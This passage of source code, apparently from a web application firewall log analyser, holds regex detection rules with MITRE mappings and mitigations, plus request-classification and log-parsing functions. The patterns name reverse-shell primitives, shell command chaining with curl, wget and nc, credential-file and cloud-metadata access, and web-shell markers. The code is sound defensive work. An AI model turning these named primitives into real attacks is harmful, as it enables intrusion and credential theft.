    mitreTechnique: "T1083",
    mitreName: "File and Directory Discovery",
    description: "Directory traversal sequence (../) attempting to escape the web root and read arbitrary files or directories.",
    mitigation: "Canonicalize and validate paths against an allowlist root; reject any resolved path outside the target directory.",
    confidence: 88,
    target: "url"
  },
  {
    id: "930110",
    attackType: "Local File Inclusion (LFI)",
    category: "Path Traversal",
    msg: "LFI: Sensitive System File Access (/etc/passwd, win.ini)",
    pattern: /(\/etc\/passwd|c:\\windows\\win\.ini|boot\.ini|\/etc\/shadow)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1005",
    mitreName: "Data from Local System",
    description: "Request targeting a sensitive operating-system file (passwd/shadow/win.ini), indicating attempted local file disclosure.",
    mitigation: "Block access to sensitive paths at the web server layer and validate all file-path inputs against an allowlist.",
    confidence: 95,
    target: "url"
  },
  {
    id: "930120",
    attackType: "Remote File Inclusion (RFI)",
    category: "Path Traversal",
    msg: "RFI: Remote File Stream Wrapper (php://filter, file://)",
    pattern: /(php:\/\/filter|php:\/\/input|file:\/\/|expect:\/\/|data:\/\/|phar:\/\/|zip:\/\/|compress\.zlib:\/\/)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Stream-wrapper abuse (php://, file://, expect://, phar://) used to include remote/local content or execute code via file inclusion.",
    mitigation: "Disable dangerous PHP stream wrappers, avoid dynamic includes, and validate include paths against an allowlist.",
    confidence: 94,
    target: "url"
  },
  {
    id: "930130",
    attackType: "Path Traversal (Null Byte / Encoded Backslash)",
    category: "Path Traversal",
    msg: "Path Traversal: Null Byte & Encoded Backslash Bypass",
    pattern: /(%00|\.\.\\|\.\.%5c|%252e%252e)/i,
    sev: "HIGH",
    mitreTechnique: "T1083",
    mitreName: "File and Directory Discovery",
    description: "Traversal variant using null bytes, encoded backslashes, or double-encoding to slip past input filters.",
    mitigation: "Strip null bytes, decode input recursively, and reject paths containing traversal sequences after full decoding.",
    confidence: 84,
    target: "url"
  },
  {
    id: "930140",
    attackType: "LFI (Proc & Secret File Disclosure)",
    category: "Path Traversal",
    msg: "LFI: /proc & Credential File Access (/proc/self, ~/.ssh)",
    pattern: /(\/proc\/self\/|\/var\/lib\/mysql|\/home\/[a-z0-9_\-]+\/\.ssh|\/root\/\.ssh|~\/\.ssh)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1005",
    mitreName: "Data from Local System",
    description: "Access attempt against process memory (/proc/self) or credential material (~/.ssh), signaling high-impact file disclosure.",
    mitigation: "Block /proc and credential paths at the reverse proxy and enforce strict chroot/virtual filesystem confinement.",
    confidence: 93,
    target: "url"
  },
  {
    id: "930200",
    attackType: "XXE (DOCTYPE / ENTITY Declaration)",
    category: "Path Traversal",
    msg: "XXE: XML DOCTYPE / ENTITY Declaration Injection",
    pattern: /(<!DOCTYPE\s+[a-zA-Z0-9_:]+|<!ENTITY\s+[a-zA-Z0-9_:]+\s+(SYSTEM|PUBLIC)|\\x3c!DOCTYPE|&#x3c;!DOCTYPE)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "XML external entity declaration (DOCTYPE/ENTITY SYSTEM/PUBLIC) injected into an XML body to trigger file reads or internal requests.",
    mitigation: "Disable DTD/entity expansion in the XML parser (always reject DOCTYPE) and use JSON where possible.",
    confidence: 92,
    target: "body"
  },
  {
    id: "930210",
    attackType: "XXE (External Entity Fetch)",
    category: "Path Traversal",
    msg: "XXE: External Entity Reference to file/http/expect",
    pattern: /(&[a-zA-Z0-9_:]+;\s*(SYSTEM|PUBLIC)|<!ENTITY[^>]*(file|http|expect|ftp):\/\/)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "External entity reference resolving to file://, http:// or expect:// \u2014 the active exfiltration step of an XXE attack.",
    mitigation: "Reject XML with DOCTYPE entirely and disable external general/parameter entity resolution in the parser.",
    confidence: 91,
    target: "body"
  },
  // --------------------------------------------------- SSRF / Open Redirect
  {
    id: "932100",
    attackType: "SSRF (Cloud Metadata / IMDS)",
    category: "SSRF",
    msg: "SSRF: Cloud Provider IMDS Metadata Endpoint Access (169.254.169.254)",
    pattern: /(169\.254\.169\.254|metadata\.google\.internal|latest\/meta-data)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Request targeting the cloud instance-metadata service (169.254.169.254 / metadata.google.internal) \u2014 a credential theft primitive.",
    mitigation: "Block link-local/metadata IPs at the network layer and enforce outbound egress allowlists for the application.",
    confidence: 97,
    target: "url"
  },
  {
    id: "932120",
    attackType: "SSRF (Loopback / Private Network Probe)",
    category: "SSRF",
    msg: "SSRF: Internal Loopback / Private Network Probe (localhost, 127.0.0.1)",
    pattern: /(localhost|127\.0\.0\.1|0\.0\.0\.0|10\.\d+\.\d+\.\d+|192\.168\.\d+\.\d+)/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "SSRF attempt against loopback or private RFC1918 ranges, probing internal services that should never be reachable from the edge.",
    mitigation: "Validate URL host resolution and block non-public destinations; use a forward-proxy with an egress allowlist.",
    confidence: 86,
    target: "url"
  },
  {
    id: "934100",
    attackType: "SSRF (Internal URL with Scheme)",
    category: "SSRF",
    msg: "SSRF: http(s) URL Pointing to Internal/Private Target",
    pattern: /(https?:\/\/)(127\.|10\.|192\.168\.|172\.(1[6-9]|2[0-9]|3[01])\.|0\.0\.0\.0|localhost|metadata\.google|169\.254)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "A URL-carrying parameter resolves to an internal/private destination, indicating server-side request forgery intent.",
    mitigation: "Resolve and validate target hosts, blocking loopback, link-local and RFC1918 ranges before fetching.",
    confidence: 92,
    target: "url"
  },
  {
    id: "934110",
    attackType: "SSRF (Alternate URL Scheme)",
    category: "SSRF",
    msg: "SSRF: Non-HTTP Scheme (gopher://, dict://, ftp://)",
    pattern: /(gopher:\/\/|dict:\/\/|ftp:\/\/)/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Use of non-HTTP URL schemes (gopher/dict/ftp) that can smuggle raw TCP payloads into internal services.",
    mitigation: "Restrict URL fetching to http(s) only and reject all other schemes in URL-fetching endpoints.",
    confidence: 90,
    target: "url"
  },
  {
    id: "934120",
    attackType: "SSRF (Obfuscated IP)",
    category: "SSRF",
    msg: "SSRF: Obfuscated IP Addressing (decimal/hex/octal)",
    pattern: /(2130706433|0x7f000001|017700000001|0x7f\.[0-9a-f]+|0177\.0\.0\.1|127\.1\b|127\.0\.0\.2)/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "IP address obfuscation (decimal/hex/octal forms of 127.0.0.1 and friends) used to bypass literal blacklist filters.",
    mitigation: "Normalize hosts to canonical dotted-quad and re-check against blocklists after resolution.",
    confidence: 89,
    target: "url"
  },
  {
    id: "934130",
    attackType: "SSRF (Internal Hostname)",
    category: "SSRF",
    msg: "SSRF: Internal Hostname Reference (.internal/.local/.corp)",
    pattern: /(\b\w+\.(internal|local|lan|corp|intranet)\b|\.internal\b|\.corp\b|\.intranet\b)/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Reference to an internal DNS namespace that should never appear in external client requests.",
    mitigation: "Split-horizon DNS and block resolution of internal namespaces from public-facing application hosts.",
    confidence: 84,
    target: "url"
  },
  {
    id: "934140",
    attackType: "Open Redirect",
    category: "SSRF",
    msg: "Open Redirect: External URL in Redirect Parameter",
    pattern: /((?:url|redirect|return|next|target|dest(?:ination)?|continue|rurl|out|go|link|path|forward|uri)\s*[=:]\s*)(https?:\/\/|\/\/|\\\/\\\/)/i,
    sev: "MEDIUM",
    mitreTechnique: "T1566.002",
    mitreName: "Phishing: Spearphishing Link",
    description: "Redirect parameter pointing to an external or protocol-relative URL, enabling phishing and OAuth token theft via open redirect.",
    mitigation: "Only allow relative redirects or validate destinations against an explicit internal allowlist.",
    confidence: 76,
    target: "url"
  },
  // ----------------------------------------------- Command Injection / RCE
  {
    id: "932110",
    attackType: "Command Injection (Shell Command Chain)",
    category: "Command Injection",
    msg: "RCE: OS Shell Command Execution Chain (cat, ls, whoami, id)",
    pattern: /(;\s*(cat|ls|whoami|id|pwd|curl|wget|nc|bash)|\|\s*(cat|whoami|id|bash)|\$\(whoami\)|`whoami`)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1059.004",
    mitreName: "Command and Scripting Interpreter: Unix Shell",
    description: "Shell command chaining (;, |, $(), backticks) with a command word, indicating operating-system command injection.",
    mitigation: "Never pass user input to a shell; use execve-style APIs with argument arrays and strict input validation.",
    confidence: 93,
    target: "url"
  },
  {
    id: "932130",
    attackType: "RCE (Reverse Shell / Interpreter)",
    category: "Command Injection",
    msg: "RCE: Reverse Shell / Remote Execution Primitive (/bin/sh, powershell)",
    pattern: /(\/bin\/sh|\/bin\/bash|powershell\.exe|nc\s+-e)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1059.004",
    mitreName: "Command and Scripting Interpreter: Unix Shell",
    description: "Reverse-shell or interpreter-launch primitive indicating an attempt to establish interactive remote code execution.",
    mitigation: "Egress restrictions on outbound connections plus strict input validation and non-shell process execution.",
    confidence: 94,
    target: "url"
  },
  {
    id: "932140",
    attackType: "Command Injection (Windows / Newline)",
    category: "Command Injection",
    msg: "RCE: Windows Command or Newline Injection (cmd /c, whoami)",
    pattern: /((?:\r?\n|%0a|;|&&|\|\||\|)\s*(cmd\.exe|cmd\s+\/c|powershell|whoami|systeminfo|tasklist|net\s+user|del\s+|rmdir\s+))/i,
    sev: "CRITICAL",
    mitreTechnique: "T1059.003",
    mitreName: "Command and Scripting Interpreter: Windows Command Shell",
    description: "Windows command injection or newline-separated command injection targeting PowerShell/cmd execution.",
    mitigation: "Block command separators in input, use argument-array process execution, and harden the host shell policy.",
    confidence: 90,
    target: "url"
  },
  {
    id: "932150",
    attackType: "Command Injection (Substitution)",
    category: "Command Injection",
    msg: "RCE: Command Substitution ($(...) / backticks)",
    pattern: /(\$\((?:id|whoami|cat|ls|pwd|uname|ifconfig|hostname|wget|curl|bash)\)|`(?:id|whoami|ls|cat|uname|pwd)`)/i,
    sev: "HIGH",
    mitreTechnique: "T1059.004",
    mitreName: "Command and Scripting Interpreter: Unix Shell",
    description: "Command substitution via $(...) or backticks, executing a command and returning its output inline.",
    mitigation: "Validate input against strict allowlists and avoid shell evaluation of any dynamic content.",
    confidence: 85,
    target: "url"
  },
  // ---------------------------------------------- Scanner / Bot / Probing
  {
    id: "913100",
    attackType: "Scanner/Bot (Vulnerability Scanner User-Agent)",
    category: "Scanner / Bot",
    msg: "Bot Detection: Known Security Vulnerability Scanner User-Agent",
    pattern: /(sqlmap|nikto|nmap|gobuster|dirbuster|wpscan|nuclei|acunetix|masscan|zgrab|dirsearch|ffuf|hydra|metasploit|nessus|burpsuite|owasp|zap|shodan|censys|fofa|gophish|jaeger|whatweb|fimap)/i,
    sev: "HIGH",
    mitreTechnique: "T1595.002",
    mitreName: "Active Scanning: Vulnerability Scanning",
    description: "User-Agent identifying a known vulnerability scanner or exploitation framework (sqlmap, nikto, nuclei, metasploit, etc.).",
    mitigation: "Auto-block scanner fingerprints and rate-limit unfamiliar traffic; validate scanner IPs via threat-intel feeds.",
    confidence: 90,
    target: "user-agent"
  },
  {
    id: "913110",
    attackType: "Scanner/Bot (Automated Client Fingerprint)",
    category: "Scanner / Bot",
    msg: "Bot Detection: Headless/Automated Client User-Agent",
    pattern: /(python-requests|scrapy|Go-http-client|libwww-perl|Wget\/|Apache-HttpClient|Java\/[0-9]|okhttp|PhantomJS|HeadlessChrome|axios\/)/i,
    sev: "LOW",
    mitreTechnique: "T1595.001",
    mitreName: "Active Scanning: Scanning IP Blocks",
    description: "Automated HTTP client fingerprint (python-requests, scrapy, headless browser). May be a bot/scrAPI or benign tooling \u2014 heuristic signal only.",
    mitigation: "Treat as low-confidence; combine with behavior (velocity, path probing) before enforcing blocks.",
    confidence: 55,
    target: "user-agent",
    heuristic: true
  },
  {
    id: "913130",
    attackType: "Scanner/Bot (Sensitive Path Probe)",
    category: "Scanner / Bot",
    msg: "Scanner: Sensitive File/Path Probing (.env, .git, config)",
    pattern: /(^|\/)(\.env|\.git|\.aws|\.ssh|\.svn|\.hg|\.DS_Store|\.htaccess|\.bashrc|\.bash_history|config\.php|wp-config\.php|adminer\.php|phpmyadmin|web\.config|backup\.(zip|tar|gz|sql)|composer\.(json|lock)|package-lock\.json|\.gitlab-ci\.yml|\.terraform|\.kube)/i,
    sev: "MEDIUM",
    mitreTechnique: "T1595.001",
    mitreName: "Active Scanning: Scanning IP Blocks",
    description: "Request probing for sensitive paths or exposed configuration/credential files, typical of automated reconnaissance.",
    mitigation: "Block requests to sensitive paths at the edge; monitor for repeated probing from a single source.",
    confidence: 78,
    target: "uri"
  },
  // ---------------------------------------------- CRLF / Header Injection
  {
    id: "933100",
    attackType: "CRLF Injection (Response Splitting)",
    category: "Command Injection",
    msg: "CRLF: Response Splitting / Line Break Injection",
    pattern: /(%0d%0a|\r\n|\r|\n)/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Carriage-return/line-feed sequence injected into a value that is reflected into HTTP headers, enabling response splitting.",
    mitigation: "Reject CR/LF characters in header values and sanitize/encode any user input reflected in responses.",
    confidence: 88,
    target: "url"
  },
  {
    id: "933110",
    attackType: "CRLF Injection (Header Injection)",
    category: "Command Injection",
    msg: "CRLF: HTTP Header Injection (Set-Cookie/Location)",
    pattern: /(\r?\n\s*(set-cookie|location|content-type|refresh)\s*:|%0d%0a\s*(set-cookie|location|content-type|refresh)\s*:)/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Line-break sequence followed by a spoofed HTTP header (Set-Cookie/Location), attempting to poison responses or hijack sessions.",
    mitigation: "Strip CR/LF from all header values and forbid user-controlled header names.",
    confidence: 90,
    target: "url"
  },
  // ------------------------------------------------------ LDAP Injection
  {
    id: "935100",
    attackType: "LDAP Injection",
    category: "Command Injection",
    msg: "LDAP: Filter Injection Primitive (*)(|(objectClass=)",
    pattern: /(\*\)\s*(\(|\))|\(\|\s*\(objectclass|\|\(\s*uid\s*=\s*\*|member\s*=\s*\*\)\))/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "LDAP filter injection using wildcard/boolean primitives to alter directory-search semantics and bypass authentication.",
    mitigation: "Escape LDAP special characters, use parameterized directory queries, and never build filters via string concatenation.",
    confidence: 84,
    target: "url"
  },
  {
    id: "935110",
    attackType: "LDAP Injection (Filter Bypass)",
    category: "Command Injection",
    msg: "LDAP: Authentication Filter Bypass (&(uid=*))",
    pattern: /(\(\s*(uid|cn|userPassword|objectclass)\s*=\s*\*|&\s*\(\s*(uid|cn)\s*=)/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Wildcard-anchored LDAP bind filter (&(uid=*)) designed to bypass directory authentication checks.",
    mitigation: "Use an LDAP SDK with filter escaping and validate input against a strict character allowlist.",
    confidence: 84,
    target: "url"
  },
  // --------------------------------------------------- File Upload Attacks
  {
    id: "933200",
    attackType: "File Upload (Executable Extension)",
    category: "Command Injection",
    msg: "File Upload: Executable / Double Extension Bypass",
    pattern: /(\.[a-z0-9]{2,6}(\.[a-z0-9]{1,6}){1,}\s*$|\.(php[0-9]?|phtml|asp|aspx|jsp|jspx|cgi|pl|py|sh|exe|jar|war|msi|dll)\s*$|\.(php|asp|jsp|cgi|pl|py|sh)\.[a-z0-9]{1,6})/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Upload filename carrying an executable extension or double-extension (.php.jpg) to bypass extension allowlists and enable code execution.",
    mitigation: "Validate content-type and magic bytes, store uploads outside the web root, and serve with forced-download headers.",
    confidence: 82,
    target: "url"
  },
  {
    id: "933201",
    attackType: "File Upload (Script Content)",
    category: "Command Injection",
    msg: "File Upload: Server-Side Script Content (<?php)",
    pattern: /(<\?php|<\?=|<\?php\s|<script[^>]*language\s*=\s*['"]?php)/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Uploaded content contains server-side script markers (<?php), indicating a web shell or polyglot payload disguised as a benign file.",
    mitigation: "Scan upload content for script markers, store outside web root, and deny execution on the upload directory.",
    confidence: 84,
    target: "body"
  },
  // ------------------------------------------------------ Deserialization
  {
    id: "934200",
    attackType: "Deserialization (Java / ViewState)",
    category: "Command Injection",
    msg: "Deserialization: Java Serialized Stream / ASP.NET ViewState Marker",
    pattern: /(rO0AB|AC ED 00 05|\xac\xed\x00\x05|%ac%ed%00%05|__VIEWSTATE|_VIEWSTATE)/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Marker for a Java-serialized object stream (rO0AB / AC ED 00 05) or ASP.NET ViewState \u2014 a signature of deserialization-attack tooling.",
    mitigation: "Disable deserialization of untrusted data, use HMAC-signed ViewState, and block serialized-stream markers at the WAF.",
    confidence: 90,
    target: "url"
  },
  {
    id: "934210",
    attackType: "Deserialization (Known Gadget)",
    category: "Command Injection",
    msg: "Deserialization: Exploit Gadget / Type Injection Marker",
    pattern: /(ysoserial|commons-collections|commons-beanutils|gadget|py\/object|pickle|json\.net.*?type|\$type['"]?\s*[:=]\s*['"]?system\.)/i,
    sev: "HIGH",
    mitreTechnique: "T1190",
    mitreName: "Exploit Public-Facing Application",
    description: "Deserialization gadget chain or polymorphic type marker (ysoserial, commons-collections, $type) used to achieve remote code execution.",
    mitigation: "Do not deserialize untrusted input; restrict deserialized types via allowlists and upgrade libraries patched against known gadgets.",
    confidence: 86,
    target: "url"
  },
  // -------------------------------------------------------- Web Shells
  {
    id: "933210",
    attackType: "Web Shell (Named Backdoor)",
    category: "Command Injection",
    msg: "Web Shell: Known Backdoor Filename (c99/r57/b374k/wso)",
    pattern: /(c99\.php|r57\.php|b374k|wso\.php|alfa\.php|shell\.php|cmd\.php|webshell|backdoor\.php|safemode\.php|bobkat\.php|jaws\.php|minishop)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1505.003",
    mitreName: "Server Software Component: Web Shell",
    description: "Request for a known web-shell/backdoor filename, indicating a compromised or planted remote administration script.",
    mitigation: "Search the document root for these filenames, remove the backdoor, rotate credentials, and remediate the initial compromise vector.",
    confidence: 93,
    target: "uri"
  },
  {
    id: "933220",
    attackType: "Web Shell (Code Execution Marker)",
    category: "Command Injection",
    msg: "Web Shell: PHP Code Execution Marker (eval($_POST))",
    pattern: /(eval\s*\(\s*\$_(get|post|request|cookie)|assert\s*\(\s*\$_(get|post|request)|system\s*\(\s*\$_(get|post|request)|shell_exec\s*\(\s*\$_(get|post|request)|passthru\s*\(\s*\$_(get|post|request)|base64_decode\s*\(\s*\$_(get|post|request)|gzuncompress\s*\(\s*\$_(get|post|request)|preg_replace\s*\([^)]*\/[a-z]*e\/)/i,
    sev: "CRITICAL",
    mitreTechnique: "T1505.003",
    mitreName: "Server Software Component: Web Shell",
    description: "PHP code-execution construct (eval/system/base64_decode on superglobals) characteristic of obfuscated web shells.",
    mitigation: "Disable dangerous PHP functions (eval, system, assert) in production and scan uploaded content for execution markers.",
    confidence: 92,
    target: "body"
  }
];
var MAX_RULES_REPORTED = 6;
var SPECIFICITY = {
  "933210": 7,
  "933220": 7,
  "930200": 6,
  "930210": 6,
  "934200": 6,
  "934210": 6,
  "930110": 5,
  "930140": 5,
  "933200": 5,
  "933201": 5,
  "935100": 5,
  "935110": 5,
  "933100": 5,
  "933110": 5,
  "934140": 5,
  "934100": 5,
  "934110": 5,
  "934120": 5,
  "934130": 5,
  "930120": 4,
  "930100": 3,
  "930130": 3
};
function specificityOf(ruleId) {
  return SPECIFICITY[ruleId] || 0;
}
function classifyRequest(method, uri, queryString, headers, body, statusCode = 403) {
  const query = queryString || "";
  const fullUrl = (uri || "/") + (query ? "?" + query : "");
  const urlViews = buildPayloadViews(fullUrl);
  const uriViews = buildPayloadViews(uri || "/");
  const bodyViews = buildPayloadViews(body || "");
  const uaLower = (getHeader(headers, "user-agent") || "").toLowerCase();
  const matchedRules = [];
  for (const rule of DETECTION_RULES) {
    const scanGroups = [];
    if (rule.target === "user-agent") {
      scanGroups.push({ views: [{ label: "raw", content: uaLower }], location: "user-agent" });
    } else if (rule.target === "uri") {
      scanGroups.push({ views: uriViews, location: "url" });
    } else if (rule.target === "body") {
      scanGroups.push({ views: bodyViews, location: "body" });
    } else {
      scanGroups.push({ views: urlViews, location: "url" });
      scanGroups.push({ views: bodyViews, location: "body" });
    }
    let best = null;
    for (const group of scanGroups) {
      for (let v = 0; v < group.views.length; v++) {
        const match = rule.pattern.exec(group.views[v].content);
        if (match) {
          if (!best || v < best.view) {
            best = { view: v, text: match[0] || rule.id, location: group.location };
          }
          break;
        }
      }
    }
    if (best) {
      let confidence2 = rule.confidence;
      if (best.view > 0) confidence2 = Math.min(99, confidence2 + 15);
      if (rule.heuristic) {
        const corroborated = matchedRules.some((r) => r.category === rule.category);
        if (!corroborated) confidence2 = Math.max(40, confidence2 - 20);
      }
      matchedRules.push({
        ruleId: rule.id,
        ruleMessage: rule.msg,
        category: rule.category,
        severity: rule.sev,
        patternMatched: best.text.length > 120 ? best.text.slice(0, 120) + "\u2026" : best.text,
        attackType: rule.attackType,
        confidenceScore: confidence2,
        mitreTechnique: rule.mitreTechnique,
        mitreName: rule.mitreName,
        description: rule.description,
        mitigation: rule.mitigation,
        matchedLocation: best.location,
        decodeDepth: best.view,
        heuristic: rule.heuristic
      });
    }
  }
  if (matchedRules.length === 0) {
    return {
      attackCategory: "Benign",
      severity: "BENIGN",
      riskScore: 0,
      matchedRules: [],
      suggestedAction: statusCode >= 400 ? "BLOCKED" : "ALLOWED",
      attackType: "None",
      confidenceScore: 0,
      primaryMitreTechnique: "",
      decodeDepth: 0
    };
  }
  matchedRules.sort(
    (a, b) => sevRank[b.severity] - sevRank[a.severity] || specificityOf(b.ruleId) - specificityOf(a.ruleId) || (b.confidenceScore || 0) - (a.confidenceScore || 0)
  );
  const catStats = /* @__PURE__ */ new Map();
  for (const r of matchedRules) {
    const s = catStats.get(r.category) || { count: 0, maxSev: "LOW" };
    s.count += 1;
    if (sevRank[r.severity] > sevRank[s.maxSev]) s.maxSev = r.severity;
    catStats.set(r.category, s);
  }
  let dominantCategory = matchedRules[0].category;
  let bestCategoryValue = -1;
  for (const [cat, s] of catStats.entries()) {
    const maxSpec = Math.max(
      ...matchedRules.filter((r) => r.category === cat).map((r) => specificityOf(r.ruleId))
    );
    const value = sevRank[s.maxSev] * 10 + Math.min(s.count, 9) + maxSpec / 100;
    if (value > bestCategoryValue) {
      bestCategoryValue = value;
      dominantCategory = cat;
    }
  }
  const catRules = matchedRules.filter((r) => r.category === dominantCategory);
  const primary = catRules[0];
  const domCount = catStats.get(dominantCategory).count;
  let maxSev = catStats.get(dominantCategory).maxSev;
  if (domCount >= 3 && sevRank[maxSev] < 5) {
    maxSev = sevRank[maxSev] === 4 ? "CRITICAL" : sevRank[maxSev] === 3 ? "HIGH" : maxSev;
  }
  if (matchedRules.every((r) => r.heuristic) && sevRank[maxSev] > 2) {
    maxSev = "LOW";
  }
  const avgConfidence = Math.round(
    catRules.reduce((sum, r) => sum + (r.confidenceScore || 0), 0) / catRules.length
  );
  let confidence = avgConfidence;
  if (domCount >= 2) confidence = Math.min(99, confidence + 5);
  confidence = Math.min(99, Math.max(5, confidence));
  let score = sevRank[maxSev] === 5 ? 90 : sevRank[maxSev] === 4 ? 70 : sevRank[maxSev] === 3 ? 50 : 30;
  score += Math.round((confidence - 60) * 0.4);
  score += Math.min(domCount * 4, 12);
  score = Math.max(0, Math.min(100, score));
  const action = score >= 50 ? "BLOCKED" : score > 0 ? "LOGGED" : "ALLOWED";
  return {
    attackCategory: dominantCategory,
    severity: maxSev,
    riskScore: score,
    matchedRules: matchedRules.slice(0, MAX_RULES_REPORTED),
    suggestedAction: action,
    attackType: primary.attackType || dominantCategory,
    confidenceScore: confidence,
    primaryMitreTechnique: primary.mitreTechnique || "",
    decodeDepth: primary.decodeDepth || 0
  };
}

// src/utils/parser.ts
function parseWafLogFile(fileContent, fileName = "") {
  const events = [];
  const lines = fileContent.split("\n");
  if (fileContent.trim().startsWith("[") && fileContent.trim().endsWith("]")) {
    try {
      const parsed = JSON.parse(fileContent);
      if (Array.isArray(parsed)) {
        for (let i = 0; i < parsed.length; i++) {
          const item = parsed[i];
          const ev = parseJsonObjectToLogEvent(item, i);
          if (ev) events.push(ev);
        }
        if (events.length > 0) return events;
      }
    } catch {
    }
  }
  let lineIndex = 0;
  for (const line of lines) {
    const trimmed = line.trim();
    if (!trimmed) continue;
    lineIndex++;
    let ev = null;
    if (trimmed.startsWith("{") && trimmed.endsWith("}")) {
      try {
        const item = JSON.parse(trimmed);
        ev = parseJsonObjectToLogEvent(item, lineIndex);
      } catch {
      }
    }
    if (!ev && (trimmed.includes("timestamp") || trimmed.includes("httpRequest"))) {
      try {
        const item = JSON.parse(trimmed);
        if (item.httpRequest) {
          ev = parseAwsWafLog(item, lineIndex);
        }
      } catch {
      }
    }
    if (!ev) {
      ev = parseCombinedLogLine(trimmed, lineIndex);
    }
    if (!ev) {
      ev = parseGenericLogLine(trimmed, lineIndex);
    }
    if (ev) {
      events.push(ev);
    }
  }
  return events;
}
function parseJsonObjectToLogEvent(obj, index) {
  try {
    const clientIp = obj.clientIp || obj.ip || obj.client_ip || obj.remote_addr || "192.168.1.100";
    const method = (obj.method || obj.httpMethod || obj.request_method || "GET").toUpperCase();
    const uri = obj.uri || obj.path || obj.url || obj.request_uri || "/";
    const queryString = obj.queryString || obj.query || obj.query_string || "";
    const headers = obj.headers || { "User-Agent": obj.userAgent || obj.user_agent || "Mozilla/5.0" };
    const body = obj.requestBody || obj.body || obj.payload || "";
    const statusCode = Number(obj.statusCode || obj.status || obj.httpStatus || 403);
    const timestamp = obj.timestamp ? new Date(obj.timestamp).toISOString() : new Date(Date.now() - index * 6e4).toISOString();
    const classification = classifyRequest(
      method,
      uri,
      queryString,
      headers,
      body,
      statusCode
    );
    const action = obj.action ? obj.action.toUpperCase() : classification.suggestedAction;
    return {
      id: obj.id || `evt-${Date.now()}-${index}-${Math.floor(Math.random() * 1e3)}`,
      timestamp,
      clientIp,
      method,
      uri,
      queryString,
      headers,
      requestBody: body,
      statusCode,
      action,
      responseSize: Number(obj.responseSize || obj.bytes || 1240),
      userAgent: headers["user-agent"] || headers["User-Agent"] || "Mozilla/5.0",
      attackCategory: obj.attackCategory || classification.attackCategory,
      attackType: obj.attackType || classification.attackType,
      severity: obj.severity || classification.severity,
      riskScore: obj.riskScore !== void 0 ? obj.riskScore : classification.riskScore,
      matchedRules: obj.matchedRules || classification.matchedRules,
      country: obj.country || "Unknown",
      city: obj.city || "Unknown",
      isp: obj.isp || "Unknown ISP",
      logFormat: "Custom_JSON"
    };
  } catch {
    return null;
  }
}
function parseAwsWafLog(item, index) {
  const req = item.httpRequest || {};
  const clientIp = req.clientIp || "185.220.101.5";
  const method = (req.method || "GET").toUpperCase();
  const uri = req.uri || "/";
  const queryString = req.args || "";
  const headersObj = {};
  if (Array.isArray(req.headers)) {
    for (const h of req.headers) {
      if (h.name && h.value) headersObj[h.name] = h.value;
    }
  }
  const classification = classifyRequest(
    method,
    uri,
    queryString,
    headersObj,
    req.body || "",
    403
  );
  return {
    id: `aws-${item.timestamp || Date.now()}-${index}`,
    timestamp: new Date(item.timestamp || Date.now()).toISOString(),
    clientIp,
    method,
    uri,
    queryString,
    headers: headersObj,
    requestBody: req.body || "",
    statusCode: item.action === "BLOCK" ? 403 : 200,
    action: item.action === "BLOCK" ? "BLOCKED" : "ALLOWED",
    responseSize: 1540,
    userAgent: headersObj["user-agent"] || "AWS-WAF-Collector",
    attackCategory: classification.attackCategory,
    attackType: classification.attackType,
    severity: classification.severity,
    riskScore: classification.riskScore,
    matchedRules: classification.matchedRules,
    logFormat: "AWS_WAF"
  };
}
function parseCombinedLogLine(line, index) {
  const regex = /^(\S+)\s+\S+\s+\S+\s+\[([^\]]+)\]\s+"([A-Z]+)?\s*([^\s"]+)?\s*(HTTP\/[0-9\.]+)?\s*"\s+(\d{3})\s+(\d+|-)\s*"([^"]*)"\s*"([^"]*)"/i;
  const match = line.match(regex);
  if (!match) return null;
  const clientIp = match[1];
  const dateStr = match[2];
  const method = (match[3] || "GET").toUpperCase();
  const fullUri = match[4] || "/";
  const statusCode = parseInt(match[6], 10) || 403;
  const bytes = match[7] === "-" ? 0 : parseInt(match[7], 10);
  const referer = match[8];
  const userAgent = match[9];
  const [uri, queryString = ""] = fullUri.split("?");
  const headers = {
    "User-Agent": userAgent,
    Referer: referer
  };
  const classification = classifyRequest(
    method,
    uri,
    queryString,
    headers,
    "",
    statusCode
  );
  return {
    id: `log-${Date.now()}-${index}`,
    timestamp: parseApacheDate(dateStr),
    clientIp,
    method,
    uri,
    queryString,
    headers,
    requestBody: "",
    statusCode,
    action: statusCode >= 400 ? "BLOCKED" : "ALLOWED",
    responseSize: bytes,
    userAgent,
    attackCategory: classification.attackCategory,
    attackType: classification.attackType,
    severity: classification.severity,
    riskScore: classification.riskScore,
    matchedRules: classification.matchedRules,
    logFormat: "NGINX_Combined"
  };
}
function parseGenericLogLine(line, index) {
